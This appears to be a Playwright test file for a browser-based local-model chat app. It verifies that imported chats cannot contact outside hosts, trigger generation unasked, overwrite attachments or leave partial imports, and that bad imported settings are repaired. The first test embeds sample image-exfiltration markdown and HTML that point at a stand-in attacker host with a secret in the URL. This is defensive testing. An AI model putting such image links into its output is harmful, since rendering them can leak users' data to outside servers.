// Nothing shown in a chat may contact another address by itself, and
// imported chats can't break the app or ask the model anything. (The
// fixture fails any test in which a request leaves localhost.)
import { test, expect, check, sleep, sent, seedStorage, send, readChats, readAttachments, attachText } from "../support/fixtures.js";

test.use({ fakeWorker: true });

const M = "Qwen2.5-0.5B-Instruct-q4f32_1-MLC";
const user = content => ({ role: "user", content });
const reply = content => ({ role: "assistant", content });

async function start(page) {
  await seedStorage(page, {
    "webllm-settings": { model: M, defaultPersona: "friendly", settingsVersion: 2 },
    "webllm-cached-models": [M],
    "webllm-model-health": { [M]: { ok: true } },
  });
  await page.goto("/");
  await expect(page.locator(".status-bar")).toContainText("Model loaded successfully");
}

async function importChats(page, sessions, expected) {
  await page.click("button[title=Settings]");
  await page.locator("input.import-chats-input").setInputFiles({
    name: "chats.json", mimeType: "application/json",
    buffer: Buffer.from(JSON.stringify({ version: 1, type: "webllm-sessions", sessions })),
  });
  await page.click("text=Back");
  await expect(page.locator(".status-bar")).toContainText(expected);
}

async function open(page, title) {
  await page.click('button[title="Chat history"]');
  await page.click(`.session-item:has-text("${title}")`);
}

test("an image in a reply is a link, and loads nothing", async ({ page }) => {
  await start(page);
  await importChats(page, [{ id: "i", title: "Images", messages: [user("q"), reply(
    "Here ![a chart](https://evil.example/leak?d=SECRET)\n\n![][r] <img src='https://evil.example/raw'>\n\n[r]: https://evil.example/ref\n\n<think>![t](https://evil.example/think)</think>")] }], "Imported 1 session");
  await open(page, "Images");
  const md = page.locator(".message.assistant .md");
  await expect(md.locator('a[href="https://evil.example/leak?d=SECRET"]').first()).toHaveText("🖼 a chart");
  expect(await page.locator(".message img").count()).toBe(0);
  await sleep(300);
});

test("the page's policy blocks other addresses even if markup gets through", async ({ page }) => {
  await start(page);
  const blocked = await page.evaluate(async () => {
    const seen = [];
    document.addEventListener("securitypolicyviolation", e => seen.push(e.effectiveDirective));
    document.body.insertAdjacentHTML("beforeend",
      `<img src="http://localhost:1/x.png"><div style="background:url(http://localhost:1/y.png)">.</div>`);
    await fetch("http://localhost:1/").catch(() => {});
    await new Promise(r => setTimeout(r, 300));
    return seen.sort();
  });
  expect(blocked).toEqual(["connect-src", "img-src", "img-src"]);
});

test("the app itself stays within the policy", async ({ page }) => {
  const problems = [];
  page.on("console", m => /Content Security Policy/i.test(m.text()) && problems.push(m.text()));
  page.on("pageerror", e => problems.push(e.message));
  await start(page);
  await send(page, "md");
  await page.click("button[title=Settings]");
  await sleep(500);
  expect(problems).toEqual([]);
});

test("damaged chats are skipped; the good ones are imported and open", async ({ page }) => {
  await start(page);
  await importChats(page, [
    { id: "bad1", messages: [null] },
    { id: { a: 1 }, messages: [user("x")] },
    { id: "bad2", messages: [user(42)] },
    { id: "good", title: "Good chat", messages: [user("q"), reply("the good answer")] },
  ], "Imported 1 new session, skipped 3 damaged chats");
  expect((await readChats(page)).map(c => c.id)).toEqual(["good"]);
  await open(page, "Good chat");
  await expect(page.locator(".message.assistant")).toContainText("the good answer");
  // Saving still works afterwards
  await send(page, "and then?");
  expect((await readChats(page))[0].messages.length).toBeGreaterThanOrEqual(4);
});

test("an imported question isn't asked until Retry is pressed", async ({ page }) => {
  await start(page);
  await importChats(page, [{ id: "t", title: "Unanswered", messages: [user("do this unasked")] }], "Imported 1 session");
  await open(page, "Unanswered");
  await expect(page.locator(".message.assistant")).toContainText("imported without an answer");
  await sleep(300);
  check((await sent(page, "generate")).length === 0, "nothing was asked");
  await page.click('.msg-action:has-text("Retry")');
  await expect(page.locator(".message.assistant")).toContainText("to do this unasked");
});

test("an imported document can't replace one of another chat", async ({ page }) => {
  await start(page);
  await attachText(page, "mine.txt", "My own notes.");
  await send(page, "hello");
  const [mine] = await readAttachments(page);
  await importChats(page, [{ id: "x", title: "X", messages: [user("q"), reply("a")],
    attachments: [{ id: mine.id, name: "theirs.txt", text: "Not yours." }] }], "Imported 1 session");
  const all = await readAttachments(page);
  expect(all.map(a => a.text).sort()).toEqual(["My own notes.", "Not yours."]);
  expect(all.find(a => a.id === mine.id).text).toBe("My own notes.");
});

const threeChats = [1, 2, 3].map(i => ({
  id: `c${i}`, title: `Chat ${i}`, messages: [user(`q${i}`), reply("a")], attachments: [{ name: `d${i}.txt`, text: `document ${i}` }],
}));

test("an import that fails partway saves nothing, so trying again works", async ({ page }) => {
  await start(page);
  // The second document doesn't fit: once as a request that fails later,
  // as a full disk does, and once as an error straight away
  for (const how of ["later", "now"]) {
    await page.evaluate(how => {
      const put = IDBObjectStore.prototype.put;
      let n = 0;
      window.__restorePut = () => { IDBObjectStore.prototype.put = put; };
      IDBObjectStore.prototype.put = function (value) {
        if (this.name !== "attachments" || ++n !== 2) return put.call(this, value);
        if (how === "now") throw new DOMException("Storage is full", "QuotaExceededError");
        put.call(this, value);
        return this.add(value); // the ID exists now: fails, and aborts the transaction
      };
    }, how);
    await importChats(page, threeChats, "Import failed");
    await page.evaluate(() => window.__restorePut());
    expect(await readChats(page), how).toEqual([]);
    expect(await readAttachments(page), how).toEqual([]);
  }

  await importChats(page, threeChats, "Imported 3 sessions");
  expect((await readChats(page)).map(c => c.id).sort()).toEqual(["c1", "c2", "c3"]);
  expect((await readAttachments(page)).map(a => `${a.chatId} ${a.text}`).sort())
    .toEqual(["c1 document 1", "c2 document 2", "c3 document 3"]);
});

test("without IndexedDB, a failed import saves nothing either", async ({ page, context }) => {
  await context.addInitScript(() => {
    Object.defineProperty(window, "indexedDB", { get: () => undefined, configurable: true });
  });
  await start(page);
  const chatKeys = () => page.evaluate(() => Object.keys(localStorage).filter(k => k.startsWith("webllm-session")));
  const before = await chatKeys();
  await page.evaluate(() => {
    const set = Storage.prototype.setItem;
    window.__restoreSet = () => { Storage.prototype.setItem = set; };
    Storage.prototype.setItem = function (key, value) {
      if (key === "webllm-session:c3") throw new DOMException("Storage is full", "QuotaExceededError");
      return set.call(this, key, value);
    };
  });
  await importChats(page, threeChats, "Import failed");
  expect(await chatKeys()).toEqual(before);
  await page.evaluate(() => window.__restoreSet());
  await importChats(page, threeChats, "Imported 3 sessions");
  expect((await chatKeys()).filter(k => /:c\d$/.test(k))).toHaveLength(3);
});

test("imported settings are checked, and bad saved ones repaired", async ({ page }) => {
  await start(page);
  await page.click("button[title=Settings]");
  await page.locator('input[type=file][accept=".json"]').first().setInputFiles({
    name: "settings.json", mimeType: "application/json",
    buffer: Buffer.from(JSON.stringify({ type: "webllm-settings", settings: {
      settingsVersion: 2, defaultPersona: "coder", temperature: "hot", max_tokens: -5, contextWindowSize: "big",
      maxFileSizeMB: 1e9, top_p: 0.5, system_prompt: 42,
    } })),
  });
  await page.click("text=Back");
  await expect(page.locator(".status-bar")).toContainText("Settings imported");
  await send(page, "hi");
  const { config } = (await sent(page, "generate")).at(-1);
  expect(config).toMatchObject({ temperature: 0.7, max_tokens: 16, contextWindowSize: 4096, maxFileSizeMB: 200, top_p: 0.5, defaultPersona: "coder" });

  // Saved by an earlier version, which let them in
  await seedStorage(page, {
    "webllm-settings": { model: M, defaultPersona: "friendly", settingsVersion: 2, temperature: "hot", max_tokens: -5, contextWindowSize: "big", system_prompt: 42 },
    "webllm-cached-models": [M],
    "webllm-model-health": { [M]: { ok: true } },
  });
  await page.goto("/");
  await expect(page.locator(".status-bar")).toContainText("Model loaded successfully");
  const loaded = (await sent(page, "set-config")).at(-1).config;
  expect(loaded).toMatchObject({ model: M, temperature: 0.7, max_tokens: 16, contextWindowSize: 4096 });
});

test("without IndexedDB, an import says what isn't kept and never removes a chat", async ({ page, context }) => {
  await context.addInitScript(() => {
    Object.defineProperty(window, "indexedDB", { get: () => undefined, configurable: true });
  });
  // 48 chats here already: room for 2 more
  const mine = Array.from({ length: 48 }, (_, i) => ({ id: `mine${i}`, title: `Mine ${i}`, preview: "", model: M, persona: "friendly", ts: 1000 + i }));
  await seedStorage(page, {
    "webllm-settings": { model: M, defaultPersona: "friendly", settingsVersion: 2 },
    "webllm-cached-models": [M],
    "webllm-model-health": { [M]: { ok: true } },
    "webllm-sessions-index": mine,
    ...Object.fromEntries(mine.map(c => [`webllm-session:${c.id}`, [user(`mine ${c.id}`), reply("a")]])),
  });
  await page.goto("/");
  await expect(page.locator(".status-bar")).toContainText("Model loaded successfully");

  const long = Array.from({ length: 30 }, (_, i) => [user(`q${i}`), reply("a")]).flat();
  await importChats(page, [
    { id: "old", ts: 1e12, title: "Old", messages: [user("old"), reply("a")] },
    { id: "long", ts: 1.2e12, title: "Long", messages: long },
    { id: "doc", ts: 1.1e12, title: "Doc", messages: [user("doc"), reply("a")], attachments: [{ name: "d.txt", text: "x" }] },
  ], "⚠ Imported 2 new sessions, skipped 1 chat that didn't fit (at most 50 here)");
  await expect(page.locator(".status-bar")).toContainText("Only the last 40 messages of 1 chat were kept");
  await expect(page.locator(".status-bar")).toContainText("Documents are kept only until you close or reload this page");
  const ids = await page.evaluate(() => JSON.parse(localStorage.getItem("webllm-sessions-index")).map(c => c.id));
  expect(ids).toHaveLength(50);
  expect(ids).toEqual(expect.arrayContaining([...mine.map(c => c.id), "long", "doc"]));

  await attachText(page, "note.txt", "A note.");
  await expect(page.locator(".status-bar")).toContainText("this browser can't save documents");
});

test("a persona prompt that is too long isn't imported, and one that doesn't fit is named", async ({ page }) => {
  await seedStorage(page, {
    "webllm-settings": { model: M, defaultPersona: "custom", settingsVersion: 2, system_prompt: "Be brief." },
    "webllm-cached-models": [M],
    "webllm-model-health": { [M]: { ok: true } },
  });
  await page.goto("/");
  await expect(page.locator(".status-bar")).toContainText("Model loaded successfully");
  await page.click("button[title=Settings]");
  await page.locator('input[type=file][accept=".json"]').first().setInputFiles({
    name: "settings.json", mimeType: "application/json",
    buffer: Buffer.from(JSON.stringify({ type: "webllm-settings", settings: { settingsVersion: 2, defaultPersona: "custom", top_p: 0.5, system_prompt: "x".repeat(8001) } })),
  });
  await expect(page.locator(".system-prompt-editor")).toHaveAttribute("maxlength", "8000");
  await page.click("text=Back");
  await expect(page.locator(".status-bar")).toContainText("except the Custom persona's instructions: they are longer than 8,000 characters");
  await send(page, "hi");
  expect((await sent(page, "generate")).at(-1).config).toMatchObject({ top_p: 0.5, system_prompt: "Be brief." });
});

test("the upload size warns when the browser doesn't tell the memory", async ({ page, context }) => {
  await context.addInitScript(() => {
    Object.defineProperty(navigator, "deviceMemory", { get: () => undefined });
  });
  await start(page);
  await page.click("button[title=Settings]");
  const slider = page.locator('input[type=range][max="200"]');
  await slider.fill("50");
  await expect(page.locator(".upload-warning")).toHaveCount(0);
  await slider.fill("120");
  await expect(page.locator(".upload-warning")).toContainText("a PDF over 50 MB can close the page");
});
